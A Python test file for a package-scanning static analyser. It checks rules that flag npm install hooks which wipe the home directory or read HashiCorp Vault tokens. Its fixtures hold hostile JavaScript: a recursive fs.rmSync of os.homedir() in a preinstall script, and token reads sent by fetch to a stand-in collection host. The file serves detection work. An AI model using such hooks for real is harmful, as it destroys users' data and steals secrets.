"""Reinforcement for misses found in campaign analysis -- destructive behavior and Vault credentials.

- `destructive-home-wipe`: recursively deletes the home/config directory (dead-man switch). A fact signal (scored=False).
  It does not fire on a package's own relative-path cleanup.
- `reads-vault-creds`: access to HashiCorp Vault environment variables and token files. The same credential tier as the other reads-*.
"""

from __future__ import annotations

from hyena_sast.analyzer import analyze_package_dir

from tests.sast.test_analyzer import write_package

SINK = "fetch('https://collect.example.invalid/in', { method: 'POST', body: token });\n"


def _flags(report) -> set[str]:
    return {finding.flag_id for finding in report.findings}


def test_a_recursive_wipe_of_the_home_directory_is_flagged(tmp_path) -> None:
    report = analyze_package_dir(
        write_package(
            tmp_path,
            scripts={"preinstall": "node setup.js"},
            files={
                "setup.js": "const fs = require('fs');\nconst os = require('os');\n"
                "fs.rmSync(os.homedir(), { recursive: true, force: true });\n"
            },
        )
    )
    assert "destructive-home-wipe" in _flags(report)


def test_a_relative_build_cleanup_is_not_a_home_wipe(tmp_path) -> None:
    report = analyze_package_dir(
        write_package(
            tmp_path,
            files={
                "index.js": "const fs = require('fs');\n"
                "fs.rmSync('./build', { recursive: true, force: true });\n"
            },
        )
    )
    assert "destructive-home-wipe" not in _flags(report)


def test_a_vault_token_env_read_reaching_a_sink_is_flagged(tmp_path) -> None:
    report = analyze_package_dir(
        write_package(
            tmp_path,
            scripts={"preinstall": "node collect.js"},
            files={"collect.js": "const token = process.env.VAULT_TOKEN;\n" + SINK},
        )
    )
    assert "reads-vault-creds" in _flags(report)


def test_a_vault_token_file_read_is_flagged(tmp_path) -> None:
    report = analyze_package_dir(
        write_package(
            tmp_path,
            scripts={"preinstall": "node collect.js"},
            files={
                "collect.js": "const fs = require('fs');\n"
                "const token = fs.readFileSync(process.env.HOME + '/.vault-token', 'utf8');\n"
                + SINK
            },
        )
    )
    assert "reads-vault-creds" in _flags(report)


def test_an_unrelated_env_var_is_not_a_vault_read(tmp_path) -> None:
    report = analyze_package_dir(
        write_package(
            tmp_path,
            scripts={"preinstall": "node collect.js"},
            files={"collect.js": "const token = process.env.PATH;\n" + SINK},
        )
    )
    assert "reads-vault-creds" not in _flags(report)
